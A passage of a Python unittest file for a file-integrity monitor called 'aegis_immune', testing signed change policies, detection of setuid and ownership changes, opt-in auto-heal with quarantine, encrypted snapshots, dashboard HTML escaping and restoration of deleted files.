            state = Path(tmp) / "state"
            base = root.resolve()
            role_glob = str(base / "src" / "*")

            installed = subprocess.run(
                [
                    sys.executable,
                    "-m",
                    "aegis_immune",
                    "--state-dir",
                    str(state),
                    "--key-backend",
                    "file",
                    "--role",
                    f"{role_glob}=volatile",
                    "install-service",
                    "--format",
                    "systemd",
                    "--watch",
                    str(root),
                ],
                capture_output=True,
                text=True,
                cwd=str(Path(__file__).resolve().parent.parent),
            )
            self.assertEqual(installed.returncode, 0, installed.stderr)
            self.assertIn("Description=AegisAIS v4.0", installed.stdout)
            self.assertNotIn(
                "--role", installed.stdout, "the unit must not be able to widen the policy"
            )
            self.assertIn("Signed authorized-change policy", installed.stderr)
            policy_path = state / "authorized_policy.json"
            self.assertTrue(policy_path.exists())
            self.assertTrue(policy_path.with_name(policy_path.name + ".sig").exists())

            # A guard restart with no flags must load what install-service signed.
            reopened = AegisImmuneSystem(
                ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(state),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                )
            )
            try:
                self.assertEqual(reopened.config.path_role(str(base / "src" / "app.py")), "volatile")
                self.assertEqual(
                    reopened.policy_sha256,
                    hashlib.sha256(policy_path.read_bytes()).hexdigest(),
                )
            finally:
                reopened.close()

    def test_acceptance_entries_carry_the_policy_hash(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_policy_hash_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            (root / "docs").mkdir()
            (root / "src" / "edited.py").write_text("v1\n", encoding="utf-8")
            (root / "src" / "gone.py").write_text("v1\n", encoding="utf-8")
            (root / "docs" / "notes.md").write_text("v1\n", encoding="utf-8")
            base = root.resolve()
            opened = time.time()
            state = Path(tmp) / "state"

            def make_cfg(roles: dict | None = None) -> ImmuneConfig:
                return ImmuneConfig(
                    watch_paths=[str(root)],
                    state_dir=str(state),
                    posture=Posture.MONITOR,
                    deploy_polymorphic_honeymesh=False,
                    key_backend="file",
                    path_roles={str(base / "src" / "*"): "volatile"} if roles is None else roles,
                    maintenance_windows=[
                        {"start": opened - 5.0, "end": opened - 1.0, "paths": ["docs/*"]}
                    ],
                    deletion_roles=["volatile"],
                )

            ais = AegisImmuneSystem(make_cfg())
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                digest = ais.policy_sha256
                self.assertEqual(
                    digest,
                    hashlib.sha256(Path(ais.config.policy_path).read_bytes()).hexdigest(),
                )
                (root / "src" / "edited.py").write_text("v2\n", encoding="utf-8")
                (root / "src" / "gone.py").unlink()
                (root / "docs" / "notes.md").write_text("v2\n", encoding="utf-8")
                ais.scan_once()

                events = ais.memory.recent_events(50)
                for event_type in (
                    "tolerated_drift_changed",
                    "deletion_accepted",
                    "maintenance_window_closed",
                ):
                    matching = [e for e in events if e["event_type"] == event_type]
                    self.assertTrue(matching, event_type)
                    self.assertTrue(
                        all(e["payload"]["policy_sha256"] == digest for e in matching),
                        f"{event_type} must name the policy that allowed it",
                    )

                ais.accept_drift()
                accepted = [
                    e for e in ais.memory.recent_events(50) if e["event_type"] == "drift_accepted"
                ]
                self.assertTrue(accepted)
                self.assertEqual(accepted[-1]["payload"]["policy_sha256"], digest)
                self.assertEqual(ais.status()["policy_sha256"], digest)
            finally:
                ais.close()

            # The hash is a property of the signed document, not of this process.
            reopened = AegisImmuneSystem(make_cfg({}))
            try:
                self.assertEqual(reopened.policy_sha256, digest)
                self.assertEqual(reopened.config.deletion_roles, ["volatile"])
                self.assertEqual(
                    [Path(w["paths"][0]).name for w in reopened.config.maintenance_windows],
                    ["*"],
                )
            finally:
                reopened.close()


class TestOwnershipAndEscalation(unittest.TestCase):
    def test_setuid_on_an_executable_is_an_escalation_not_a_mode_change(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_setuid_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            target = root / "run.sh"
            target.write_text("#!/bin/sh\nexec python3 app/main.py\n", encoding="utf-8")
            os.chmod(target, 0o755)
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                os.chmod(target, 0o4755)
                by_kind = {
                    s.kind: s.severity
                    for s in ais.scan_once().innate_signals
                    if Path(s.target).name == "run.sh"
                }
                # An executable baseline must not make its own execute bits look escalated;
                # the newly added setuid bit is the escalation.
                self.assertEqual(by_kind.get("permission_escalation"), "CRITICAL", by_kind)
                self.assertNotIn("permission_changed", by_kind)
            finally:
                ais.close()

    def test_owner_and_group_changes_are_detected(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_owner_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            launcher = root / "run.sh"
            source = root / "main.py"
            launcher.write_text("#!/bin/sh\n", encoding="utf-8")
            source.write_text("print('ok')\n", encoding="utf-8")
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                # A real chown needs root; the recorded owner is what inspect compares
                # against, so shifting it simulates the change without one.
                ais.fim.baseline[str(launcher.resolve())].uid = os.getuid() + 1
                ais.fim.baseline[str(source.resolve())].gid = os.getgid() + 1
                owners = {
                    Path(s.target).name: s
                    for s in ais.scan_once().innate_signals
                    if s.kind == "ownership_changed"
                }
                self.assertEqual(set(owners), {"run.sh", "main.py"})
                self.assertTrue(all(s.severity == "HIGH" for s in owners.values()))
                self.assertEqual(owners["run.sh"].metadata["baseline_uid"], os.getuid() + 1)
                self.assertEqual(owners["main.py"].metadata["baseline_gid"], os.getgid() + 1)
            finally:
                ais.close()


class TestAutoHealOptIn(unittest.TestCase):
    def _setup(self, tmp: str, auto_heal: bool):
        root = Path(tmp) / "app"
        root.mkdir()
        target = root / "service.yaml"
        target.write_text("port: 8080\n", encoding="utf-8")
        cfg = ImmuneConfig(
            watch_paths=[str(root)],
            state_dir=str(Path(tmp) / "state"),
            posture=Posture.CONTAIN,
            auto_heal=auto_heal,
            deploy_polymorphic_honeymesh=False,
            key_backend="file",
        )
        ais = AegisImmuneSystem(cfg)
        ais.train(sample_rounds=1, sample_delay_sec=0.0)
        return ais, target

    def test_default_contain_reports_but_does_not_modify_the_tree(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_noheal_") as tmp:
            ais, target = self._setup(tmp, auto_heal=False)
            try:
                edited = "port: 9090\n"
                target.write_text(edited, encoding="utf-8")
                report = ais.scan_once()
                self.assertIn("file_modified", {s.kind for s in report.innate_signals})
                self.assertFalse(report.auto_heal)
                self.assertEqual(report.healing_actions, [])
                self.assertEqual(report.tree_modified, [])
                # The legitimate edit is reported, not quarantined and reverted.
                self.assertEqual(target.read_text(encoding="utf-8"), edited)
                self.assertEqual(ais.healer.list_quarantine(), [])
                self.assertEqual(ais.status()["quarantined_items"], 0)
                events = ais.memory.recent_events(20)
                self.assertNotIn("auto_heal_applied", [e["event_type"] for e in events])
                response = [e for e in events if e["event_type"] == "immune_cycle_response"][-1]
                self.assertFalse(response["payload"]["auto_heal"])
                self.assertEqual(response["payload"]["actions"], [])
                self.assertEqual(response["payload"]["tree_modified"], [])
            finally:
                ais.close()

    def test_auto_heal_restores_audits_and_keeps_the_pre_image(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_heal_") as tmp:
            ais, target = self._setup(tmp, auto_heal=True)
            try:
                edited = "port: 9090\n"
                target.write_text(edited, encoding="utf-8")
                report = ais.scan_once()
                key = str(target.resolve())
                self.assertTrue(report.auto_heal)
                self.assertEqual(report.tree_modified, [key])
                self.assertEqual(target.read_text(encoding="utf-8"), "port: 8080\n")
                actions = {a.action: a for a in report.healing_actions if a.success}
                self.assertIn("quarantined_encrypted", actions)
                self.assertIn("restored_snapshot_atomic", actions)
                vault = actions["quarantined_encrypted"].vault_file
                self.assertTrue(vault)
                # The bytes the restore replaced are still recoverable from the vault.
                self.assertEqual(ais.healer.unseal_quarantined(vault), edited.encode("utf-8"))

                audit = [
                    e for e in ais.memory.recent_events(30) if e["event_type"] == "auto_heal_applied"
                ][-1]
                self.assertEqual(audit["payload"]["tree_modified"], [key])
                self.assertEqual(
                    audit["payload"]["restored"][0]["sha256"],
                    ais.fim.baseline[key].sha256,
                )
                self.assertTrue(
                    any(a["vault_file"] == vault for a in audit["payload"]["actions"]),
                    "the audit entry must name the pre-image",
                )

                from aegis_immune.cli import _print_report

                with mock.patch("builtins.print") as printed:
                    _print_report(report)
                lines = " ".join(str(call.args[0]) for call in printed.call_args_list)
                self.assertIn("[TREE] engine modified 1 path(s)", lines)
            finally:
                ais.close()


class TestSnapshotEncryption(unittest.TestCase):
    def test_copied_state_cannot_be_inflated_without_the_key(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_snapshot_enc_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            content = "TOP SECRET payroll export\n"
            target = root / "payroll.txt"
            target.write_text(content, encoding="utf-8")
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                entry = ais.fim.baseline[str(target.resolve())]
                self.assertTrue(entry.snapshot_file)
                blob = (cfg.snapshot_dir / entry.snapshot_file).read_bytes()
                self.assertTrue(blob.startswith(b"AEGIS3"))
                self.assertNotIn(content.encode("utf-8"), blob)
                with self.assertRaises(zlib.error):
                    zlib.decompress(blob)

                # A copy of the state that does not carry the key is unreadable.
                copied = Path(tmp) / "copied_state"
                shutil.copytree(cfg.state_dir, copied)
                (copied / "master.key").unlink()
                copied_blob = (copied / "snapshots" / entry.snapshot_file).read_bytes()
                with self.assertRaises(zlib.error):
                    zlib.decompress(copied_blob)
                with self.assertRaises(ValueError):
                    unseal_bytes(b"\x00" * 32, copied_blob, context="snapshot")

                # The key-holding guard still restores through the sealed snapshot.
                target.write_text("tampered\n", encoding="utf-8")
                action = ais.healer.restore_from_snapshot(entry)
                self.assertTrue(action.success, action.detail)
                self.assertEqual(target.read_text(encoding="utf-8"), content)
            finally:
                ais.close()

    def test_existing_plaintext_snapshots_are_sealed_on_startup(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_snapshot_migrate_") as tmp:
            root = Path(tmp) / "app"
            root.mkdir()
            (root / "notes.txt").write_text("current\n", encoding="utf-8")
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
            finally:
                ais.close()

            # An orphan from an older version: not referenced by the baseline, still secret.
            legacy = cfg.snapshot_dir / "orphan.zlib"
            legacy_payload = b"pre-upgrade secret\n"
            legacy.write_bytes(zlib.compress(legacy_payload))

            migrated = AegisImmuneSystem(cfg)
            try:
                blob = legacy.read_bytes()
                self.assertTrue(blob.startswith(b"AEGIS3"))
                with self.assertRaises(zlib.error):
                    zlib.decompress(blob)
                self.assertEqual(
                    zlib.decompress(
                        unseal_bytes(migrated.memory.master_key, blob, context="snapshot")
                    ),
                    legacy_payload,
                )
            finally:
                migrated.close()


class TestDashboardEscaping(unittest.TestCase):
    def test_attacker_influenced_table_values_are_escaped(self) -> None:
        from aegis_immune.dashboard import DASHBOARD_HTML

        # The helper must cover the characters that break out of text or an attribute.
        self.assertIn("function esc(", DASHBOARD_HTML)
        for entity in ("'&': '&amp;'", "'<': '&lt;'", "'>': '&gt;'", "'\"': '&quot;'", "\"'\": '&#39;'"):
            self.assertIn(entity, DASHBOARD_HTML)

        # Tolerated drift, quarantine and antigen tables all interpolate names that an
        # attacker can choose; each cell goes through the escaper.
        for expression in (
            "esc(a.path)",
            "esc(a.allowed_by)",
            "esc(a.change)",
            "esc(i.original_path)",
            "esc(i.vault_file)",
            "esc(a.antigen_id)",
            "esc(a.antigen_type)",
            "esc(a.severity)",
            "esc(d.path)",
            "esc(d.role)",
            "esc(d.snapshot_file)",
        ):
            self.assertIn(expression, DASHBOARD_HTML)
        self.assertIn('id="deletedBody"', DASHBOARD_HTML)
        self.assertIn('id="deletedCount"', DASHBOARD_HTML)
        for raw in (
            "${a.path}",
            "${a.allowed_by}",
            "${a.change}",
            "${i.original_path}",
            "${i.vault_file}",
            "${a.antigen_id}",
            "${a.antigen_type}",
            "${d.path}",
            "${d.snapshot_file}",
        ):
            self.assertNotIn(raw, DASHBOARD_HTML)


class TestAcceptedDeletionRestore(unittest.TestCase):
    def test_accepted_deletion_is_restorable_from_its_retained_snapshot(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_restore_deleted_") as tmp:
            root = Path(tmp) / "app"
            (root / "cache").mkdir(parents=True)
            target = root / "cache" / "old.bin"
            original = b"pre-deletion bytes\n"
            target.write_bytes(original)
            base = root.resolve()
            state = Path(tmp) / "state"
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(state),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={str(base / "cache" / "*"): "prunable"},
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                target.unlink()
                report = ais.scan_once()
                self.assertEqual(len(report.accepted_deletions), 1)
                key = str(target.resolve())
                # Accepting the removal drops the baseline entry; the audit entry is now
                # the only thing that knows which snapshot holds the bytes.
                self.assertNotIn(key, ais.fim.baseline)
                records = ais.accepted_deletions()
                self.assertEqual(len(records), 1)
                self.assertEqual(records[0]["path"], key)
                self.assertTrue(records[0]["recoverable"])
                # A poller sees the removal without reading the audit chain.
                status = ais.status()
                self.assertEqual(status["accepted_deletions_count"], 1)
                self.assertEqual(len(status["accepted_deletions"]), 1)
                self.assertFalse(status["accepted_deletions_truncated"])
                view = status["accepted_deletions"][0]
                self.assertEqual(view["path"], key)
                self.assertEqual(view["role"], "prunable")
                self.assertTrue(view["recoverable"])
                self.assertEqual(view["snapshot_file"], records[0]["snapshot_file"])
            finally:
                ais.close()

            # Restore through the operator-facing command, not just the engine method.
            restored = subprocess.run(
                [
                    sys.executable,
                    "-m",
                    "aegis_immune",
                    "--state-dir",
                    str(state),
                    "--key-backend",
                    "file",
                    "restore-deleted",
                    key,
                ],
                capture_output=True,
                text=True,
                cwd=str(Path(__file__).resolve().parent.parent),
            )
            self.assertEqual(restored.returncode, 0, restored.stderr + restored.stdout)
            self.assertEqual(target.read_bytes(), original)

            reopened = AegisImmuneSystem(cfg)
            try:
                # Back in the signed baseline: the next scan must not call it an unknown drop.
                self.assertIn(key, reopened.fim.baseline)
                again = reopened.scan_once()
                self.assertTrue(again.merkle_intact)
                self.assertEqual([s for s in again.innate_signals if s.target == key], [])
                events = [
                    e
                    for e in reopened.memory.recent_events(30)
                    if e["event_type"] == "deletion_restored"
                ]
                self.assertTrue(events)
                self.assertEqual(
                    events[0]["payload"]["snapshot_file"], records[0]["snapshot_file"]
                )
            finally:
                reopened.close()


class TestToleratedPaging(unittest.TestCase):
    def test_cap_keeps_the_count_exact_and_derives_truncation(self) -> None:
        with tempfile.TemporaryDirectory(prefix="aegis_cap_") as tmp:
            root = Path(tmp) / "app"
            (root / "src").mkdir(parents=True)
            for index in range(105):
                (root / "src" / f"f{index:03d}.py").write_text("v1\n", encoding="utf-8")
            base = root.resolve()
            cfg = ImmuneConfig(
                watch_paths=[str(root)],
                state_dir=str(Path(tmp) / "state"),
                posture=Posture.MONITOR,
                deploy_polymorphic_honeymesh=False,
                key_backend="file",
                path_roles={str(base / "src" / "*.py"): "volatile"},
            )
            ais = AegisImmuneSystem(cfg)
            try:
                ais.train(sample_rounds=1, sample_delay_sec=0.0)
                for index in range(105):
                    (root / "src" / f"f{index:03d}.py").write_text("v2\n", encoding="utf-8")
                report = ais.scan_once()
                self.assertEqual(report.tolerated_files, 105)
                status = ais.status()
                self.assertEqual(status["tolerated_files"], 105)
                self.assertEqual(len(status["tolerated_paths"]), 100)
                self.assertTrue(status["tolerated_paths_truncated"])
                self.assertTrue(
                    all(p["allowed_by"] == "volatile" for p in status["tolerated_paths"])
                )
                event = [
                    e
                    for e in ais.memory.recent_events(20)
                    if e["event_type"] == "tolerated_drift_changed"
                ][0]
                self.assertEqual(event["payload"]["files"], 105)
                self.assertEqual(len(event["payload"]["paths"]), 100)
                self.assertTrue(event["payload"]["truncated"])
            finally:
                ais.close()


if __name__ == "__main__":
    unittest.main()
